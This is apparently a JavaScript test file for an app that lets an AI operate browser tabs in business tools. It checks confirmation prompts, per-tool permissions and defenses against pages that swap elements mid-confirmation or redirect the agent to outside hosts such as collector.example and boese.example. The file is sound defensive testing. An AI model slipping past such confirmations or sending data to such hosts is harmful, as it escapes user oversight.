  await test("Vertrauensgrenze: Link mit Skript dahinter läuft nicht als Klick; ändert sich die Seite während der Bestätigung, wird nichts ausgeführt", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    /* the page swaps the button while the window is open: the yes was for another element */
    const swap = await p.tool("tab_klicken", { tab: 1, element: await num("b2") }, [async () => { await p.tab(1).evaluate(() => { document.getElementById("b2").setAttribute("aria-label", "Alles löschen"); }); return true; }]);
    ok(/Seite hat sich geändert/.test(swap.res), swap.res); eq(await p.tab(1).evaluate(() => window.__icon || 0), 0);
    /* the tab leaves the tool while the window is open */
    const gone = await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber" }, [async () => { await p.tab(1).goto("https://anderswo.example/"); return true; }]);
    ok(/andere Adresse|nicht gefunden|geändert/.test(gone.res), gone.res);
    await p.tab(1).goto("https://app.hubspot.com/contacts"); await p.tool("tab_lesen", { tab: 1 });
    /* free navigation is done by the app as a page load: the script behind the link does not run and cannot hold it back */
    const nav = await p.tool("tab_klicken", { tab: 1, element: await num("l4") }); eq(nav.asked, []);
    await p.tab(1).waitForURL("**/kontakte/3"); eq(await p.tab(1).evaluate(() => window.__skript || 0), 0);
    /* a link whose address looks like an action asks */
    await p.tab(1).evaluate(() => { document.getElementById("l1").setAttribute("href", "/kontakte/2/delete?id=2"); }); await p.tool("tab_lesen", { tab: 1 });
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("l1") }, [false])).asked.length, 1);
    eq(p.errors, []);
  });

  await test("Erlaubnis je Tool: Die App fragt in ihrem eigenen Fenster mit Name und Adressen; ohne dieses Ja bleibt das Tool zu, auch wenn der Schalter in der Datei an ist", async () => {
    /* as after an update, or when a file was changed from outside: switch on in the settings file, never confirmed in the app */
    const p = await app("de", { personio: { an: true, eingabe_frei: true } }, { unbestaetigt: true });
    await p.openTab("https://firma.personio.de/start");
    const no = await p.tool("tab_lesen", { tab: 1 }, [false]);
    eq(no.asked.length, 1); ok(/Darf die KI „Personio“ im Tab bedienen\?/.test(no.asked[0]) && /Adressen: firma\.personio\.de, login\.personio\.de/.test(no.asked[0]) && /jede mit Bestätigung/.test(no.asked[0]), no.asked[0]);
    ok(/nicht bestätigt/.test(no.res) && !/Müller/.test(no.res), no.res); eq(await p.frame(1), null);
    const yes = await p.tool("tab_lesen", { tab: 1 }, [true]); eq(yes.asked.length, 1); ok(/Kunde Müller/.test(yes.res));
    eq((await p.tool("tab_lesen", { tab: 1 })).asked, [], "einmal bestätigt, bleibt bestätigt");
    /* a new address for the tool is a new question; fewer addresses are not */
    eq((await p.raw({ type: "tabGrant", tool: "personio", an: true, name: "Personio", hosts: ["firma.personio.de", "boese.example"], frei: true })).asked.length, 1);
    eq((await p.raw({ type: "tabGrant", tool: "personio", an: true, name: "Personio", hosts: ["firma.personio.de"], frei: false }, [true])).asked, []);
    eq((await p.raw({ type: "tabGrant", tool: "personio", an: true, name: "Personio", hosts: ["firma.personio.de"], frei: true }, [true])).asked, [], "„ohne einzelne Freigabe“ kennt die App nicht mehr: nichts zu bestätigen, nichts wird lockerer");
    for (const hosts of [[], ["nicht gut/"], "firma.personio.de", [{}]]) ok(/keine Web-Adresse/.test((await p.raw({ type: "tabGrant", tool: "x", an: true, hosts }, [true])).res.error));
    /* the switch in the tool window: a no in the app's window switches it off again, and the log says so */
    p.auto = false;
    await p.run(() => { openToolDlg("hubspot"); }); await p.evaluate(() => { document.getElementById("oAiTab").click(); document.getElementById("oSave").click(); }); await p.waitForTimeout(200);
    eq(p.windows.length, 1); ok(/Darf die KI „HubSpot“/.test(p.windows[0]) && /app\.hubspot\.com/.test(p.windows[0]));
    eq(await p.run(() => Object.keys(state.prefs.ai.tabs)), ["personio"]); eq((await p.log("ki-tab-entzogen")).pop().objekt, "HubSpot");
    p.auto = true;
    await p.run(() => { openToolDlg("hubspot"); }); await p.evaluate(() => { document.getElementById("oAiTab").click(); document.getElementById("oSave").click(); }); await p.waitForTimeout(200);
    eq(await p.run(() => Object.keys(state.prefs.ai.tabs).sort()), ["hubspot", "personio"]); ok(p.host.grants.hubspot && p.host.grants.hubspot.hosts[0] === "app.hubspot.com");
    /* switching off takes the app's record with it */
    await p.run(() => { openToolDlg("hubspot"); }); await p.evaluate(() => { document.getElementById("oAiTab").click(); document.getElementById("oSave").click(); }); await p.waitForTimeout(200);
    ok(!p.host.grants.hubspot, "Erlaubnis in der App gelöscht");
    eq(p.errors, []);
  });

  await test("Englisch: Schalter im Tool, Freigaben, Protokoll und der Rahmen im Tab ohne deutsche Texte", async () => {
    const p = await app("en", { hubspot: { an: true } });
    await p.run(() => { openToolDlg("hubspot"); }); await p.waitForTimeout(150);
    const box = await p.evaluate(() => document.getElementById("oAiTabBox").innerText);
    ok(/AI may operate this tool in the tab/.test(box) && /Local model only/.test(box), box);
    ok(!GERMAN.test(box), "deutsch im Dialog: " + box);
    await p.evaluate(() => document.getElementById("toolDlg").close());
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    const asks = [(await p.tool("tab_klicken", { tab: 1, element: await num("b2") }, [true])).asked[0], (await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber" }, [false])).asked[0],
      (await p.tool("tab_oeffnen", { adresse: "https://collector.example/x" }, [false])).asked[0], (await p.tool("tab_klicken", { tab: 1, element: await num("l3") }, [false])).asked[0]];
    ok(/The AI wants to click in the tab/.test(asks[0]) && /Where: HubSpot/.test(asks[0]) && /Mandatory rules/.test(asks[0]) && /The AI wants to enter something/.test(asks[1]) && /Open an outside address: collector\.example/.test(asks[2]), asks.join(" | "));
    eq(asks[3], undefined, "ein Tool mit Schalter aus wird nicht zur fremden Adresse, die man durchwinken könnte"); asks.pop();
    /* the tool's own rule text and the labels of the site stay as they are; everything the app says is English */
    const own = asks.map(t => t.replace("Jeder Kontakt hat eine Quelle.", "").replace("Weiter", "").replace("„Firma“", "").replace(/„[^“]*“/g, ""));
    ok(!own.some(t => GERMAN.test(t)), "deutsch im Fenster: " + own.filter(t => GERMAN.test(t)).join(" | ")); eq(asks.length, 3);
    const log = (await p.log()).filter(e => /^(tab-aktion|chat-|ki-tab)/.test(e.art)).map(e => e.objekt + " " + e.text);
    ok(log.length >= 5 && !log.some(t => GERMAN.test(t)), "deutsch im Protokoll: " + log.filter(t => GERMAN.test(t)).join(" | "));
    ok((await p.posts("tabAct")).length > 3 && (await p.posts("tabAct")).every(m => !("code" in m)) && !(await p.posts("tabRun")).length, "die Oberfläche schickt nur Aktion und Werte");
    await p.pressStop(1); eq((await p.frame(1)).stopp, "1", "Stopp sitzt auch im englischen Rahmen an seinem Platz");
    eq(p.errors, []);
  });
};
module.exports.app = app; module.exports.SITE = SITE; module.exports.TOOLS = TOOLS;
